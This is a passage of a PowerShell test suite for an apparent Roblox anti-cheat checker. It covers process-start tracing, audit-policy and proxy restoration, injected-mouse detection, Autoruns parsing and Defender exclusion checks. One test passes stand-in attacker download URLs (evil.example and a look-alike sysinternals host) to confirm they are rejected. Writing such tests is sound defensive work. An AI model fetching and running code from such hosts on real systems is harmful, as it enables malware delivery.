    function Get-WinEvent { $e = [PSCustomObject]@{ TimeCreated = [datetime]'2026-12-24 01:02:03' }; $e | Add-Member ScriptMethod ToXml { '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><EventData><Data Name="ProcessID">42</Data><Data Name="ImageName">\Device\HarddiskVolume3\a\b.exe</Data></EventData></Event>' }; $e }
    $r = @(Read-EtwStarts 'x.etl'); $r.Count -eq 1 -and $r[0].PID -eq 42 -and $r[0].Path -eq 'C:\a\b.exe' -and $r[0].Time.Hour -eq 1 }
T executed tracing 'only a start during the match that no other record has is reported' {
    $n = Get-Date; $global:RuleStart = $null; $global:MatchStart = $n.AddMinutes(-10); $global:MatchEnd = $n; $in = $n.AddMinutes(-5)
    $global:GuardLog = @([PSCustomObject]@{ Kind = 'PROC'; Name = 'averylongprogr'; Path = '' }); $global:ProcAuditRows = @([PSCustomObject]@{ Path = 'D:\b\other.exe' })
    $global:EtwStarts = @(@($in, 'D:\a\averylongprogramname.exe'), @($in, 'D:\b\other.exe'), @($in, 'C:\Windows\System32\x.exe'), @($n.AddMinutes(-20), 'D:\c\early.exe'), @($in, 'D:\c\missed.exe') | ForEach-Object { [PSCustomObject]@{ Time = $_[0]; PID = 1; Path = $_[1] } })
    Test-EtwAgainstGuard; $global:EtwStarts = @(); $global:ProcAuditRows = @(); $global:GuardLog = @()
    $global:Findings.Count -eq 1 -and $global:Findings[0].Detail -match '^1 program start\(s\).*missed\.exe' -and (Get-FindingInfo $global:Findings[0]).Pri -eq 2 }

$script:auditGuid = '{0CCE922B-69AE-11D9-BED3-505054503030}'
T executed audit 'the audit setting is read as a number, whatever the language of Windows' {
    $global:AuditGuid = $script:auditGuid; $other = 'PC,System,Prozessbeendigung,{0cce922c-69ae-11d9-bed3-505054503030},Keine,,0'; $mk = { param($w, $n) @($other, "PC,System,Prozesserstellung,{0cce922b-69ae-11d9-bed3-505054503030},$w,,$n") }
    (ConvertFrom-AuditBackup (& $mk 'Erfolg' 1)) -eq 1 -and (ConvertFrom-AuditBackup (& $mk 'Erfolg und Fehler' 3)) -eq 3 -and (ConvertFrom-AuditBackup (& $mk 'Keine' '"0"')) -eq 0 -and (ConvertFrom-AuditBackup @($other)) -eq -1 }
function Use-FakeAuditPolicy([int]$start, [string]$word) {
    $global:AuditGuid = $script:auditGuid; $global:AuditNow = $start; $global:AuditWord = $word; $global:AllowSystemChanges = $true; $global:AuditTouchedByUs = $false; $global:AuditEnabledByUs = $false; $global:AuditSets = 0
}
$script:auditStubs = {
    function Get-AuditNumber { $global:AuditNow }; function Get-AuditWords { $global:AuditWord }; function Get-ItemProperty { [PSCustomObject]@{} }; function New-ItemProperty {}; function New-Item {}; function Remove-ItemProperty {}
    function auditpol { $a = $args -join ' '; $global:LASTEXITCODE = 0; if ($a -match '^/set') { $global:AuditSets++; foreach ($x in @('success', 1), @('failure', 2)) { if ($a -match "/$($x[0]):enable") { $global:AuditNow = $global:AuditNow -bor $x[1] } elseif ($a -match "/$($x[0]):disable") { $global:AuditNow = $global:AuditNow -band (3 - $x[1]) } } } }
}
T executed audit 'the player''s own audit setting is the same after the run, also on a Windows in another language' {
    . $script:auditStubs; $r = @(); foreach ($n in 0..3) { Use-FakeAuditPolicy $n 'Erfolg'; Enable-ProcessAudit; $on = ($global:AuditNow -band 1) -and $global:AuditEnabledByUs; [void](Restore-ProcessAudit); $r += "$n$([int]$on)$($global:AuditNow)" }
    ($r -join ' ') -eq '010 111 212 313' }
T executed audit 'an audit setting that cannot be read is left alone' { . $script:auditStubs; Use-FakeAuditPolicy -1 ''; Enable-ProcessAudit; $global:AuditSets -eq 0 -and -not $global:AuditTouchedByUs -and $global:ProcAuditInfo -match 'left unchanged' }
T executed audit 'program starts that cannot be read from the Security log are a gap when they should be there' {
    function Get-WinEvent { throw 'access denied' }; $global:AuditEnabledByUs = $false; $global:AuditObserved = $false; [void](Get-ProcessAuditEvents (Get-Date).AddHours(-1) (Get-Date)); $a = Outcome
    $global:AuditEnabledByUs = $true; [void](Get-ProcessAuditEvents (Get-Date).AddHours(-1) (Get-Date)); $global:AuditEnabledByUs = $false; $a -eq 'CLEAN' -and (Outcome) -eq 'INCOMPLETE' }

$script:pendingFns = (@($top | Where-Object { $_.Name -in 'Save-Pending', 'Clear-Pending', 'Update-CloseUndo' }) | ForEach-Object { $_.Extent.Text }) -join "`n"
if ($env:OS -eq 'Windows_NT') {
    # these use a registry key of their own under HKEY_CURRENT_USER and remove it again
    T executed undo 'changes of a run that crashed are put back at the next start, but only what is still as the script left it' {
        . ([scriptblock]::Create($script:pendingFns)); $global:PendingKey = 'HKCU:\Software\RecRulesTest_' + [guid]::NewGuid().ToString('N'); $global:AllowSystemChanges = $true; $global:AuditGuid = $script:auditGuid
        function Get-AuditNumber { $script:auditNow }; function Read-ProxyValue { [PSCustomObject]@{ Ok = $true; Bytes = [Text.Encoding]::ASCII.GetBytes($script:proxyNow) } }; function logman { $global:LASTEXITCODE = 0 }
        function Restore-ProcessAudit { $script:did += "audit $($global:AuditSaved) $($global:AuditCmdSaved)"; $true }; function Restore-ProxyBaseline { $script:did += "proxy $($global:ProxyBaseline.Bytes -join '-')"; $true }
        $crash = { Save-Pending 'Audit' 2; Save-Pending 'AuditCmd' '1' 'String'; Save-Pending 'Proxy' ([Convert]::ToBase64String([byte[]](9, 8, 7))) 'String'; Save-Pending 'Etw' 'RecEtw_12_0a1b2c' 'String'; Microsoft.PowerShell.Management\New-ItemProperty -LiteralPath $global:PendingKey -Name Owner -Value '999999|1' -PropertyType String -Force | Out-Null }
        try {
            $script:did = @(); $script:auditNow = 3; $script:proxyNow = 'xx127.0.0.1:1'; . $crash; Restore-LeftoverChanges; $a = $script:did -join '; '; $gone = -not (Test-Path -LiteralPath $global:PendingKey)
            $script:did = @(); $script:auditNow = 0; $script:proxyNow = 'xx10.0.0.1:80'; . $crash; Restore-LeftoverChanges
            $a -eq 'audit 2 1; proxy 9-8-7' -and $gone -and $script:did.Count -eq 0 -and -not (Test-Path -LiteralPath $global:PendingKey) -and -not $global:AuditTouchedByUs -and -not $global:ProxyChangedByUs
        } finally { if (Test-Path -LiteralPath $global:PendingKey) { Microsoft.PowerShell.Management\Remove-Item -LiteralPath $global:PendingKey -Recurse -Force } } }
    T executed undo 'a change that could not be put back stays on the list' {
        . ([scriptblock]::Create($script:pendingFns)); $global:PendingKey = 'HKCU:\Software\RecRulesTest_' + [guid]::NewGuid().ToString('N'); $global:AllowSystemChanges = $true; function Get-AuditNumber { 1 }; function Restore-ProcessAudit { $false }
        try { Save-Pending 'Audit' 0; Restore-LeftoverChanges; $v = Read-Pending; $v['Audit'] -eq 0 -and $v['Owner'] -like "$PID|*" } finally { Microsoft.PowerShell.Management\Remove-Item -LiteralPath $global:PendingKey -Recurse -Force } }
    T executed undo 'while another window of the check is open its changes are left alone, and the player is asked to close it' {
        . ([scriptblock]::Create($script:pendingFns)); $global:PendingKey = 'HKCU:\Software\RecRulesTest_' + [guid]::NewGuid().ToString('N'); $global:AllowSystemChanges = $true; function Test-PendingOwner { $true }; foreach ($i in 1..3) { $global:Answers.Enqueue('') }
        try { Save-Pending 'Audit' 0; Restore-LeftoverChanges; $global:Answers.Count -eq 0 -and (Read-Pending).ContainsKey('Audit') -and ($global:TestNotes -join ' ') -match 'Another window' } finally { Microsoft.PowerShell.Management\Remove-Item -LiteralPath $global:PendingKey -Recurse -Force } }
}
T executed undo 'the owner of the list is recognised by number and start time' {
    $me = [System.Diagnostics.Process]::GetCurrentProcess(); $o = @([System.Diagnostics.Process]::GetProcesses() | Where-Object { $_.Id -ne $PID } | ForEach-Object { try { '{0}|{1}' -f $_.Id, $_.StartTime.ToFileTimeUtc() } catch {} })[0]
    (Test-PendingOwner $o) -and -not (Test-PendingOwner ($o -replace '\|.*', '|1')) -and -not (Test-PendingOwner "$PID|$($me.StartTime.ToFileTimeUtc())") -and -not (Test-PendingOwner '') }
T executed undo 'closing the window undoes exactly what is changed at that moment' {
    class RecClose {
        static [string[]]$Cmds; static [object[]]$Val
        static [void] SetCommands([string[]]$list) { [RecClose]::Cmds = $list }
        static [void] SetValue([bool]$user, [string]$key, [string]$name, [byte[]]$bytes) { [RecClose]::Val = @($user, $key, $name, $bytes) }
        static [void] SetPendingKey([string]$key) { }
        static [string] Start() { return 'OK' }
    }
    . ([scriptblock]::Create($script:pendingFns)); $global:CloseNativeOk = $true; $global:CloseWatchOn = $false; $global:PendingKey = 'HKLM:\p'; $global:ProxyRegKey = 'HKLM:\a\b'; $global:AuditGuid = '{g}'
    $global:AuditTouchedByUs = $true; $global:AuditSaved = 2; $global:AuditCmdSaved = $null; $global:EtwStarted = $true; $global:EtwName = 'RecEtw_1_abcdef'; $global:EtwFile = 'C:\t\x y.etl'; $global:ProxyChangedByUs = $true; $global:ProxyBaseline = [PSCustomObject]@{ Bytes = [byte[]](1, 2) }
    Update-CloseUndo; $c = [RecClose]::Cmds -join ' ; '; $v = [RecClose]::Val; $on = $global:CloseWatchOn
    $global:AuditTouchedByUs = $false; $global:EtwStarted = $false; $global:ProxyChangedByUs = $false; Update-CloseUndo; $global:CloseNativeOk = $false; $global:EtwFile = $null
    $on -and $c -match 'auditpol\.exe ; /set /subcategory:\{g\} /success:disable /failure:enable ; ' -and $c -match 'reg\.exe ; delete "HKLM\\' -and $c -match 'stop RecEtw_1_abcdef -ets' -and $c -match 'del /q "C:\\t\\x y\.etl"' -and $v[1] -eq 'a\b' -and ($v[3] -join '') -eq '12' -and @([RecClose]::Cmds).Count -eq 0 -and [RecClose]::Val[1] -eq '' }
if ($realPs -and (Test-Path -LiteralPath $realPs)) {
    T executed undo 'the helper for a closed window really puts back a value, runs the undo commands and clears the list' {
        $dir = Join-Path $sandbox 'closing'; New-Item -ItemType Directory -Path $dir -Force | Out-Null; [IO.File]::WriteAllText((Join-Path $dir 'h.cs'), @($helperBlocks | Where-Object { $_ -match 'class RecClose' })[0])
        [IO.File]::WriteAllText((Join-Path $dir 'run.ps1'), ($top | Where-Object { $_.Name -eq 'Add-HelperType' }).Extent.Text + "`n" + @'
Add-HelperType ([IO.File]::ReadAllText((Join-Path $PSScriptRoot 'h.cs'))); $n = 'Software\RecRulesTest_' + [guid]::NewGuid().ToString('N'); $k = "HKCU:\$n"
try {
    [void](New-Item -Path $k -Force); [void](New-Item -Path "$k-list" -Force); New-ItemProperty -LiteralPath $k -Name V -PropertyType Binary -Value ([byte[]](9, 9)) | Out-Null
    [RecClose]::SetValue($true, $n, 'V', [byte[]](1, 2, 3)); [RecClose]::SetCommands([string[]]@("$env:SystemRoot\System32\cmd.exe", ('/d /c echo x>"{0}"' -f (Join-Path $PSScriptRoot 'did it.txt')))); [RecClose]::SetPendingKey("$n-list")
    $r = [RecClose]::Undo(); $a = (Get-ItemProperty -LiteralPath $k).V -join ','; [RecClose]::SetValue($true, $n, 'V', $null); [void][RecClose]::Undo(); $b = $null -eq (Get-ItemProperty -LiteralPath $k).V
    "$r|$a|$b|$(Test-Path "$k-list")|$(Test-Path (Join-Path $PSScriptRoot 'did it.txt'))"
} finally { Remove-Item -LiteralPath $k -Recurse -Force -ErrorAction SilentlyContinue; Remove-Item -LiteralPath "$k-list" -Recurse -Force -ErrorAction SilentlyContinue }
'@)
        (@(& $realPs -NoProfile -ExecutionPolicy Bypass -File (Join-Path $dir 'run.ps1')) -join "`n") -eq 'OK|1,2,3|True|False|True' }
}
T executed mouse 'a mouse watch without a result is not counted as complete; clicks made by software in Roblox still belong to Roblox when the game has closed since' {
    class RecMouse { static [object[]]$Answer = @(); static [object[]] Stop() { return [RecMouse]::Answer } }
    function Get-ProcTable {}; $global:MouseWatchOn = $true; Stop-MouseWatch; $none = $global:Collectors['Process input: injected-mouse monitor'].State
    [RecMouse]::Answer = @('S|60|100|5', 'FG|77|5|10:00|10:01'); $global:MatchRobloxPids = @(77); $global:MouseWatchOn = $true; Stop-MouseWatch; $global:MatchRobloxPids = @()
    $first = $none -eq 'Partially Completed' -and (Get-Titles) -match 'while Roblox was the active window'; $global:Findings.Clear(); $global:FindingKeys = @{}
    $t0 = (Get-Date).Date.AddHours(9); $global:InjectedTimes = New-Object System.Collections.ArrayList; $global:MatchStart = $t0; $global:MatchEnd = $t0.AddHours(1)
    [RecMouse]::Answer = @('S|60|100|5|x|y', 'FG|77|5', 'FG|5|1', ('M|77|{0:yyyy-MM-dd HH:mm:ss}' -f $t0.AddMinutes(3)), ('M|5|{0:yyyy-MM-dd HH:mm:ss}' -f $t0.AddMinutes(4)), ('M|77|{0:yyyy-MM-dd HH:mm:ss}' -f $t0.AddMinutes(20)))
    $global:MatchRobloxPids = @(77); $global:MouseWatchOn = $true; Stop-MouseWatch; $global:MatchRobloxPids = @(); $f = @($global:Findings | Where-Object { $_.Title -match 'while Roblox was the active' })[0]
    $s = @([PSCustomObject]@{ Time = $t0.AddMinutes(1); Path = 'C:\a\x.exe' }, [PSCustomObject]@{ Time = $t0.AddMinutes(4); Path = 'C:\a\x.exe' }); $l = Test-Level3 $s @($global:InjectedTimes) '' 180 'C:\a\x.exe'
    $q = @([PSCustomObject]@{ Time = $t0.AddSeconds(59); Path = 'C:\a\x.exe' }, [PSCustomObject]@{ Time = $t0.AddSeconds(61); Path = 'C:\a\x.exe' }); $two = Test-Level3 $q @([PSCustomObject]@{ Time = $t0.AddMinutes(1) }) '' 180 'C:\a\x.exe'
    $first -and $global:InjectedTimes.Count -eq 2 -and $f.Time -eq $t0.AddMinutes(20) -and $f.Detail -match 'in 2 separate minute' -and $l.Qualifies -and $l.Linked.Count -eq 1 -and -not $two.Qualifies -and $two.SightingMinutes -eq 1 }

# ===================== the script does the steps itself (camera steps, waits, start and end) =====================
Import-Assignment '$global:StoppedByPlayer'
$stepNames = 'TrayIcons','Autoruns','CardSlots','CardSlotsBack','PhoneCables','DeviceManager','UAC','RegeditExclusions','Folders','CoreIsolation','Hotkeys','UnnecessarySoftwareCheck','ProxyLock','JoinGame','DesktopCheck','TaskManager','ProgramsLook','PowerShellDump'
$stepSpies = { foreach ($n in $stepNames) { Set-Item "function:local:Step-$n" ([scriptblock]::Create("param([switch]`$Repeat); [void]`$log.Add('$n')")) } }
function Use-Steps([string[]]$Names) { [scriptblock]::Create((@(foreach ($n in $Names) { @($top | Where-Object { $_.Name -eq $n })[0].Extent.Text }) -join "`n")) }
T executed stop 'the whole word STOP ends the run at any "press Enter"; a typing mistake does not' {
    $w = ''; $global:Answers.Enqueue(' stop '); try { [void](Read-Enter 'x') } catch { $w = [string]$_.Exception.Message }
    $global:Answers.Enqueue('stopp'); $global:Answers.Enqueue(''); $a = Read-Enter 'x'; $b = Read-Enter 'x'
    $w -eq $global:StoppedByPlayer -and $a -eq 'stopp' -and $b -eq '' -and ($global:TestCustody -join ' ') -match 'typed STOP' }
T static stop 'typing STOP is told as a stop, not as an error, and the main run still puts everything back' {
    $m = $source.Substring($source.IndexOf('# RUN / MAIN ORCHESTRATION')); $c = $m.IndexOf('-eq $global:StoppedByPlayer'); $f = $m.IndexOf("`nfinally {"); $c -gt 0 -and $f -gt $c -and $m.IndexOf('Restore-ProxyBaseline', $f) -gt 0 -and $m.IndexOf('Stop-AutorunsList', $f) -gt 0 }
T executed roblox 'the script closes Roblox itself and only asks when that does not work' {
    . ([scriptblock]::Create($rbxStub)); $global:AllowSystemChanges = $true; $script:kill = 0; function Stop-RobloxGame { $script:kill++; 1 }
    Use-Rbx @($true, $false); Wait-RobloxClosed 'x'; $a = $script:kill; Use-Rbx @($true, $true, $true, $false); $global:Answers.Enqueue(''); Wait-RobloxClosed 'x'
    $a -eq 1 -and $script:kill -eq 2 -and $global:Answers.Count -eq 0 }
T executed code 'the run code is random, easy to read, and in every place that shows the outcome' {
    $c = @(1..40 | ForEach-Object { New-RunCode }); $ok = @($c | Where-Object { $_ -cnotmatch '^[A-HJ-NP-Z2-9]{4}-[A-HJ-NP-Z2-9]{4}$' }).Count -eq 0 -and @($c | Select-Object -Unique).Count -eq 40
    $global:RunCode = 'ABCD-2345'; $t = (Get-FinalOutcomeLines) -join "`n"; $global:RunCode = ''; $n = (Get-FinalOutcomeLines) -join "`n"; $ok -and $t -match 'Run code   : ABCD-2345' -and $n -notmatch 'Run code' }
T executed setup 'a taskbar that hides itself is asked about, then noted; one that stays asks nothing; an unknown one is noted' {
    . (Use-Steps 'Assert-TaskbarVisible'); function Get-TaskbarHides { $false }; Assert-TaskbarVisible; $quiet = $global:TestNotes.Count
    function Get-TaskbarHides { $null }; Assert-TaskbarVisible; $unknown = $global:TestNotes.Count
    function Get-TaskbarHides { $true }; 1..3 | ForEach-Object { $global:Answers.Enqueue('') }; Assert-TaskbarVisible
    $quiet -eq 0 -and $unknown -eq 1 -and $global:Answers.Count -eq 0 -and ($global:TestNotes -join ' ') -match 'still set to hide itself' }
T executed store 'the script uninstalls the Store version after a YES; when Windows refuses, the player does it' {
    $global:AllowSystemChanges = $true; $script:left = 1; $script:gone = @(); function Request-SystemChange { $true }
    function Get-AppxPackage { if ($script:left -gt 0) { [PSCustomObject]@{ PackageFullName = 'ROBLOXCorporation.Roblox_1' } } }
    function Remove-StoreApp($n) { $script:gone += $n; $script:left--; '' }; $global:Answers.Enqueue('hm'); $global:Answers.Enqueue('yes'); $a = Assert-NoStoreRoblox
    $script:left = 1; function Remove-StoreApp($n) { 'refused' }; $global:Answers.Enqueue('y'); $global:Answers.Enqueue({ $script:left = 0; 'now' }); $b = Assert-NoStoreRoblox
    $a -and $b -and $script:gone.Count -eq 1 -and $global:Answers.Count -eq 0 -and @($global:Findings | Where-Object { $_.Title -match 'Store Roblox' }).Count -ge 1 }
T executed link 'every link type in both places is looked at, and a launcher that took over only one of them is found' {
    $script:reg = @{ 'HKCU:\Software\Classes\roblox-player\shell\open\command' = '"C:\Users\a\AppData\Local\Roblox\Versions\version-1\RobloxPlayerBeta.exe" %1'; 'HKLM:\Software\Classes\roblox\shell\open\command' = '"C:\Users\a\AppData\Local\NewStrap\NewStrap.exe" "%1"' }
    function Test-Path($LiteralPath) { $script:reg.ContainsKey($LiteralPath) }; function Get-ItemProperty($LiteralPath) { [PSCustomObject]@{ '(default)' = $script:reg[$LiteralPath] } }; function Get-SupportedRobloxRoots { 'C:\Users\a\AppData\Local\Roblox\Versions' }
    $n = @(Get-RobloxLinkCommand).Count; $global:Answers.Enqueue('nearly'); $global:Answers.Enqueue('no'); $bad = Assert-OfficialRobloxLink; [void]$script:reg.Remove('HKLM:\Software\Classes\roblox\shell\open\command'); $n -eq 2 -and -not $bad -and $global:Answers.Count -eq 0 -and (Assert-OfficialRobloxLink) }
T executed restart 'no game at the start of the match means that the run does not count' { function Get-RobloxPids { 11 }; $global:RunMustRestart = $false; -not (Test-SameRobloxSession @()) -and $global:RunMustRestart -and (Outcome) -eq 'INVALID' }
T executed isolation 'a protection counts when it is running, not when its switch is on' {
    $v = { param($b, $h, $r, $s, $l) Get-CoreIsolationVerdict $b $h $r $s $l }
    $all = & $v 26100 1 @(2, 5) 1 $null; $noStack = & $v 26100 1 @(2) 1 $null; $noMem = & $v 26100 1 @(5) 1 1; $unk = & $v 26100 1 $null 1 1; $none = & $v 26100 0 @() $null 0; $old = & $v 19045 1 @(2, 5) 1 $null
    $all.Ok -and -not $noStack.Ok -and ($noStack.Off -join ' ') -match 'NOT running: restart' -and -not $noMem.Ok -and -not $unk.Ok -and $unk.Text -match 'running=unknown' -and $none.Off.Count -eq 3 -and -not $old.Ok -and $old.Off.Count -eq 1 }
T executed silent 'exclusions set by policy count, a list Windows does not have is no problem, and one that may not be read is' {
    . (Use-Steps 'Get-DefenderExclusionState'); $script:deny = ''; $script:pol = $false
    function Test-Path($LiteralPath) { if ($LiteralPath -match 'Policies') { $script:pol } else { $true } }
    function Get-Item($LiteralPath) { if ($LiteralPath -match 'TemporaryPaths') { throw (New-Object System.Management.Automation.ItemNotFoundException 'x') }; if ($script:deny -and $LiteralPath -match $script:deny) { throw (New-Object System.Security.SecurityException 'no') }
        $o = [PSCustomObject]@{}; $o | Add-Member ScriptMethod GetValueNames { }; $o | Add-Member ScriptMethod GetSubKeyNames { }; $o }
    function Get-ChildItem($LiteralPath) { $o = [PSCustomObject]@{ PSChildName = 'Paths' }; $o | Add-Member ScriptMethod GetValueNames { 'C:\x' }; $o }
    $a = Get-DefenderExclusionState; $script:pol = $true; $b = Get-DefenderExclusionState; $script:pol = $false; $script:deny = 'Processes'; $c = Get-DefenderExclusionState
    $a.Ok -and $a.Total -eq 0 -and $b.Ok -and $b.Total -eq 1 -and $b.Text -match 'policy Paths: C:\\x' -and -not $c.Ok }

# ---- Autoruns ----
function New-AutorunsRun([string]$Text, [bool]$Ended = $true, [string]$Encoding = 'Unicode') {
    $d = Join-Path $sandbox ('RecAutoruns_' + [guid]::NewGuid().ToString('N')); [void][IO.Directory]::CreateDirectory($d); $o = Join-Path $d 'list.csv'; [IO.File]::WriteAllText($o, $Text, [Text.Encoding]::$Encoding)
    $p = [PSCustomObject]@{ HasExited = $Ended; Killed = $false }; $p | Add-Member ScriptMethod WaitForExit { param($n) $true }; $p | Add-Member ScriptMethod Kill { $this.Killed = $true; $this.HasExited = $true }
    $global:AutorunsRun = [PSCustomObject]@{ Why = ''; Folder = $d; Hold = $null; Proc = $p; Out = $o; Started = (Get-Date); Marks = @(); HadKey = $true }; return $d }
$autoHead = 'Time,Entry Location,Entry,Enabled,Description,Signer,Company,Image Path,Launch String,SHA-256'
T executed autoruns 'the list is taken over in both ways Windows writes text, and unsigned entries are picked out' {
    function Get-SysinternalsMarks {}; $rows = @(1..40 | ForEach-Object { "t,HKLM\Run,e$_,enabled,d,$(if ($_ -eq 7) { '(Not verified) X' } else { '(Verified) Microsoft Windows' }),c,$(if ($_ -eq 9) { 'File not found: C:\z.exe' } else { "C:\e$_.exe" }),x,h" }); $t = (@($autoHead) + $rows) -join "`r`n"
    $ok = $true; foreach ($e in 'Unicode', 'UTF8') { $d = New-AutorunsRun $t $true $e; $r = Receive-AutorunsList; if (-not $r -or $global:AutorunsRows -ne 40 -or @($global:AutorunsUnsigned).Count -ne 1 -or $global:AutorunsUnsigned[0].Entry -ne 'e7' -or (Test-Path -LiteralPath $d) -or $global:AutorunsText -notmatch '^Time,') { $ok = $false } }; $ok }
T executed autoruns 'a short list, a list with other columns and a run that never ends are not used, and the program is ended' {
    function Get-SysinternalsMarks {}; [void](New-AutorunsRun "$autoHead`r`nx,x"); $a = Receive-AutorunsList; $wa = $global:AutorunsRun.Why
    [void](New-AutorunsRun ((@('a,b') + @(1..40 | ForEach-Object { 'x,y' })) -join "`r`n")); $b = Receive-AutorunsList; $wb = $global:AutorunsRun.Why
    [void](New-AutorunsRun 'x' $false); $global:AutorunsRun.Started = (Get-Date).AddMinutes(-30); $c = Receive-AutorunsList; -not $a -and -not $b -and -not $c -and $wa -match 'not complete' -and $wb -match 'columns' -and $global:AutorunsRun.Why -match 'did not finish' -and $global:AutorunsRun.Proc.Killed }
T executed autoruns 'the tool is only used when it comes from Microsoft and passes the check; after that nobody can swap it' {
    $d = Join-Path $sandbox 'tool'; [void][IO.Directory]::CreateDirectory($d); $u = 'https://live.sysinternals.com/autorunsc64.exe'; $why = @()
    foreach ($c in @(@('https://evil.example/x.exe', ''), @('http://live.sysinternals.com/x.exe', ''), @('https://live.sysinternals.com.evil.example/x', ''), @($u, 'bad signature'))) { try { $t = Get-SysinternalsTool $u $d { param($a, $p) [IO.File]::WriteAllText($p, 'x'); $c[0] } { param($p) $c[1] }; $t.Hold.Dispose() } catch { $why += [string]$_.Exception.Message } }
    $t = Get-SysinternalsTool $u $d { param($a, $p) [IO.File]::WriteAllText($p, 'x'); $a } { param($p) '' }; $swap = $true; try { [IO.File]::WriteAllText($t.Path, 'y') } catch { $swap = $false } finally { $t.Hold.Dispose() }
    $why.Count -eq 4 -and $why[3] -match 'bad signature' -and -not $swap -and $t.Sha256.Length -eq 64 }
T executed autoruns 'a list that worked is silent; a failure, or the staff setting, shows the window' {
    . (Use-Steps 'Step-Autoruns', 'Add-SilentCheck'); $global:CameraShown = @(); function Step-Autoruns-OnCamera { $global:CameraShown += 'A' }
    $global:AutorunsRows = 900; $global:AutorunsRun = [PSCustomObject]@{ Why = 'no internet' }; function Receive-AutorunsList { $true }; Step-Autoruns; $a = $global:CameraShown.Count
    function Receive-AutorunsList { $false }; Step-Autoruns; $b = $global:CameraShown.Count; function Receive-AutorunsList { throw 'must not run' }; $global:ShowOnCamera = @('Autoruns'); try { Step-Autoruns } finally { $global:ShowOnCamera = @() }
    $a -eq 0 -and $b -eq 1 -and $global:CameraShown.Count -eq 2 -and ($global:TestCustody -join ' ') -match 'shown on camera instead no internet|shown on camera instead; no internet' }

# ---- which steps are shown ----
T executed steps 'the device list is read by the script; when it cannot be read, Device Manager is shown' {
    . (Use-Steps 'Step-DeviceManager', 'Get-DeviceRows', 'Add-SilentCheck'); $script:shown = 0; function Pause-ForCamera { $script:shown++ }; function Test-ViewerStep {}
    function Get-PnpDevice { [PSCustomObject]@{ Class = 'Monitor'; FriendlyName = 'm'; Present = $true; Status = 'OK'; Problem = 0; Manufacturer = 'x'; InstanceId = 'D\1' }; [PSCustomObject]@{ Class = 'USB'; FriendlyName = 'old'; Present = $false; Status = 'Unknown'; Problem = 45; Manufacturer = 'x'; InstanceId = 'U\1' } }
    Step-DeviceManager; $a = $script:shown; $n = @($global:DevicesAtStart).Count; $old = @($global:DevicesAtStart | Where-Object { $_.PluggedIn -eq 'no' }).Count; function Get-PnpDevice {}; Step-DeviceManager -Repeat; $b = $script:shown
    function Get-PnpDevice { [PSCustomObject]@{ Class = 'x' } }; $global:ShowOnCamera = @('DeviceManager'); try { Step-DeviceManager } finally { $global:ShowOnCamera = @() }; $a -eq 0 -and $n -eq 2 -and $old -eq 1 -and $b -eq 1 -and $script:shown -eq 2 }
T executed steps 'what a player has to do for each tier, and what staff can switch back on' {
    $log = New-Object System.Collections.ArrayList; . $stepSpies; function Save-Tier1Files($w) { [void]$log.Add('files-' + $w) }; $o = @{}
    foreach ($t in '1', '2', '3') { $tier = $t; $log.Clear(); Invoke-BeforeLaunching; Invoke-AfterLaunching; $o[$t] = $log -join ','; $log.Clear(); Invoke-BeforeLaunching -Repeat; Invoke-AfterLaunching -Repeat; $o["$t-end"] = $log -join ',' }
    $global:ShowOnCamera = @('TrayIcons', 'Folders', 'ProgramList', 'TaskManager'); try { $tier = '1'; $log.Clear(); Invoke-BeforeLaunching -Repeat; Invoke-AfterLaunching -Repeat; $all = $log -join ',' } finally { $global:ShowOnCamera = @() }
    $o['1'] -eq 'UAC,RegeditExclusions,UnnecessarySoftwareCheck,ProxyLock,JoinGame,files-START,ProgramsLook' -and $o['1-end'] -eq 'UAC,RegeditExclusions,DesktopCheck,files-END' -and
    $o['2'] -eq 'Autoruns,CardSlots,UAC,RegeditExclusions,Hotkeys,ProxyLock,JoinGame' -and $o['2-end'] -eq 'UAC,RegeditExclusions,DesktopCheck' -and
    $o['3'] -eq 'Autoruns,CardSlots,DeviceManager,UAC,RegeditExclusions,Hotkeys,ProxyLock,PhoneCables,JoinGame' -and $o['3-end'] -eq 'DeviceManager,UAC,RegeditExclusions,DesktopCheck' -and $all -eq 'TrayIcons,UAC,RegeditExclusions,Folders,DesktopCheck,files-END,PowerShellDump,TaskManager' }
T executed steps 'one desktop is counted by the script while the game loads; anything else, or the staff setting, is shown' {
    . (Use-Steps 'Step-JoinGame', 'Step-DesktopCheck', 'Add-SilentCheck'); function Wait-RobloxOpen {}; function Write-Banner {}; $global:CameraShown = @(); function Step-DesktopCheck-OnCamera { $global:CameraShown += 'D' }
    function Get-VirtualDesktopCount { 1 }; Step-JoinGame; $a = $global:CameraShown.Count; $global:ShowOnCamera = @('Desktops'); try { Step-JoinGame } finally { $global:ShowOnCamera = @() }; $b = $global:CameraShown.Count; function Get-VirtualDesktopCount { $null }; Step-JoinGame
    $a -eq 0 -and $b -eq 1 -and $global:CameraShown.Count -eq 2 -and ($global:TestCustody -join ' ') -match 'Virtual desktops \(start\)' }
T executed tier1 'the lists a Tier 1 player used to scroll through are saved, with their fingerprints in the custody log; a failure is not a pass' {
    $global:Tier1Folder = Join-Path $sandbox 't1'; [void][IO.Directory]::CreateDirectory($global:Tier1Folder); $global:FullChecks = $false; function Get-SystemStateLines { 'Windows : x' }; function Copy-ArtifactDir($l) { "OK $l" }; function Pack-EvidenceZip($d, $s, $z) { $script:zips += $z }; $script:zips = @()
    function Get-ProcTable { [PSCustomObject]@{ Name = 'a.exe'; PID = 5; PPID = 1; ParentName = 'b.exe'; Path = 'C:\none\a.exe'; Cmd = 'a.exe -x'; Created = (Get-Date) } }
    Save-Tier1Files 'START'; Save-Tier1Files 'END'; $c = $global:TestCustody -join "`n"; $csv = Get-Content -LiteralPath (Join-Path $global:Tier1Folder '01_programs_at_start.csv') -Raw
    $ok = $csv -match 'a\.exe -x' -and $c -match '01_programs_at_start\.csv; sha256 [0-9A-F]{64}' -and $c -match '28_programs_at_end\.csv; sha256' -and ($script:zips -join ',') -eq '1_PREFETCH_at_START.zip,2_RECENT_ITEMS_at_START.zip,3_PREFETCH_at_END.zip,4_RECENT_ITEMS_at_END.zip' -and $global:Collectors['Tier 1 files (end)'].State -eq 'Completed'
    function Get-ProgramRows { throw 'no list' }; Save-Tier1Files 'END'; $ok -and $global:Collectors['Tier 1 files (end)'].State -eq 'Failed' -and (Outcome) -eq 'INCOMPLETE' }
T static flow 'everything that can spoil a run is looked at before Roblox is deleted, and the game has to be open when the match window opens' {
